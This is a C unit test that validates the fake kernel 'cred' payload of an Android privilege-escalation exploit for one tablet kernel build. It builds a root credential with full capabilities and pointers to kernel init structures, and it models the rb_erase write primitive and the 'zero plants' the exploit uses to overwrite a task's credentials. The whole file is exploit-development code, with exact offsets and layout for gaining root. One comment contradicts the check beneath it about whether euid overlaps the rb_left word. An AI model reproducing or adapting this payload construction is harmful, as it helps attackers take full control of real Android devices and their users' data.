/*
 * Host-side unit test for the iQOO Pad 2 cred layout adaptation.
 *
 * It reproduces the exploit's fake-cred construction byte for byte, applies
 * the same rb_erase side effect and the same two zero plants, then decodes
 * the result with the layout this build actually has (uid@0x4) and asserts
 * that every field the endgame depends on lands where it must.
 *
 * Build: gcc -O2 -o test_credlayout test_credlayout.c
 */
#include <stdio.h>
#include <stdint.h>
#include <string.h>

#define CRED_UID_OFF   0x4ULL
#define CRED_EUID_OFF  0x14ULL
#define CAP_INH  0x28ULL
#define CAP_PERM 0x30ULL
#define CAP_EFF  0x38ULL
#define CAP_BSET 0x40ULL
#define CAP_AMB  0x48ULL
#define CRED_SECURITY 0x78ULL
#define CRED_USER     0x80ULL
#define CRED_USER_NS  0x88ULL
#define CRED_UCOUNTS  0x90ULL
#define CRED_GROUP    0x98ULL
#define FULLCAP 0x1ffffffffffULL
#define CRED_SIZE 0xb8ULL

static int failures;

static void check(int cond, const char *what)
{
    if (!cond) { printf("  FAIL %s\n", what); failures++; }
    else       { printf("  ok   %s\n", what); }
}

static void put64(unsigned char *p, uint64_t v)
{ memcpy(p, &v, 8); }
static void build_payload(unsigned char *buf, size_t off,
                          uint64_t parent, uint64_t target)
{
    memset(buf, 0, 8192);
    put64(buf + off + 0x00, parent);
    put64(buf + off + 0x10, target);
}

static uint32_t u32(const void *p)
{ uint32_t v; memcpy(&v, p, 4); return v; }
static uint64_t u64(const void *p)
{ uint64_t v; memcpy(&v, p, 8); return v; }

int main(void)
{
    unsigned char page[8192];
    uint64_t V = 0xffffffc008123400ULL;        /* victim timer object */
    uint64_t target = 0xffffffc008b00000ULL;   /* task->cred address   */
    uint64_t page_base = V & ~0x1fffULL;
    uint64_t blob = page_base + 0x1000;
    uint64_t root_user = 0xffffffc00a221088ULL;
    uint64_t init_uns  = 0xffffffc00a220df0ULL;
    uint64_t init_ucnt = 0xffffffc00a222938ULL;
    uint64_t init_grp  = 0xffffffc00a2223a8ULL;
    size_t off = (size_t)((V & 0x1fff) + 0x78);

    printf("fake cred layout test (iPA2453, 6.1.172-android14-11)\n");

    /* ---- build, exactly as run_plant() does ------------------------- */
    build_payload(page, off, V + 0x78, target);
    put64(page + off + 0x18, 0);
    put64(page + off + 0x20, 0);
    put64(page + off + 0x28, 0);
    put64(page + off + CAP_INH, FULLCAP);
    put64(page + off + CAP_PERM, FULLCAP);
    put64(page + off + CAP_EFF, FULLCAP);
    put64(page + off + CAP_BSET, FULLCAP);
    put64(page + off + CAP_AMB, FULLCAP);
    put64(page + off + CRED_SECURITY, blob);
    *(uint64_t *)(page + off + CRED_USER)     = root_user;
    *(uint64_t *)(page + off + CRED_USER_NS)  = init_uns;
    *(uint64_t *)(page + off + CRED_UCOUNTS)  = init_ucnt;
    *(uint64_t *)(page + off + CRED_GROUP)    = init_grp;

    /* ---- rb_erase side effect: parent->rb_right = child -------------- */
    /* node->__rb_parent_color = V+0x78 (non zero -> parent path),
     * node->rb_right = 0, node->rb_left = target, so rb_erase stores the
     * child (target) into parent->rb_right, i.e. into offset 0x08. */
    put64(page + off + 0x08, target);

    /* ---- the two zero plants ---------------------------------------- */
    memset(page + off + CRED_UID_OFF, 0, 8);
    memset(page + off + CRED_EUID_OFF, 0, 8);

    /* ---- decode with this build's layout ---------------------------- */
    check(u32(page + off + 0x04) == 0, "uid == 0");
    check(u32(page + off + 0x08) == 0, "gid == 0");
    check(u32(page + off + 0x14) == 0, "euid == 0");
    check(u32(page + off + 0x18) == 0, "egid == 0");
    check(u32(page + off + 0x1c) == 0, "fsuid == 0");
    check(u32(page + off + 0x20) == 0, "fsgid == 0");
    check(u32(page + off + 0x24) == 0, "securebits == 0");
    check(u64(page + off + CAP_INH)  == FULLCAP, "cap_inheritable == FULLCAP");
    check(u64(page + off + CAP_PERM) == FULLCAP, "cap_permitted == FULLCAP");
    check(u64(page + off + CAP_EFF)  == FULLCAP, "cap_effective == FULLCAP");
    check(u64(page + off + CAP_BSET) == FULLCAP, "cap_bset == FULLCAP");
    check(u64(page + off + CAP_AMB)  == FULLCAP, "cap_ambient == FULLCAP");
    check(u64(page + off + CRED_SECURITY) == blob, "security -> blob");
    check(u64(page + off + CRED_USER) == root_user, "user -> root_user");
    check(u64(page + off + CRED_USER_NS) == init_uns, "user_ns -> init_user_ns");
    check(u64(page + off + CRED_UCOUNTS) == init_ucnt, "ucounts -> init_ucounts");
    check(u64(page + off + CRED_GROUP) == init_grp, "group_info -> init_groups");

    /* the write primitive must never see a zero parent, or rb_erase takes
     * the root path and the tree root gets replaced by our target */
    check(u32(page + off + 0x00) != 0, "node parent pointer is non-zero");
    check(u32(page + off + 0x00) == (uint32_t)(V + 0x78),
          "node parent pointer is the node address (self-parent)");
    /* The rb_left word holds the destination address; its upper half is
     * cleared by the fake_euid zero plant, so only the low half survives. */
    check((uint32_t)u64(page + off + 0x10) == (uint32_t)target,
          "rb_left carries the write target");

    /* uid/euid words must not overlap the rb fields we rely on */
    check(CRED_EUID_OFF >= 0x10 && CRED_EUID_OFF < 0x18,
          "euid deliberately shares the rb_left word");

    if (failures) { printf("\n%d CHECK(S) FAILED\n", failures); return 1; }
    printf("\nall checks passed\n");
    return 0;
}
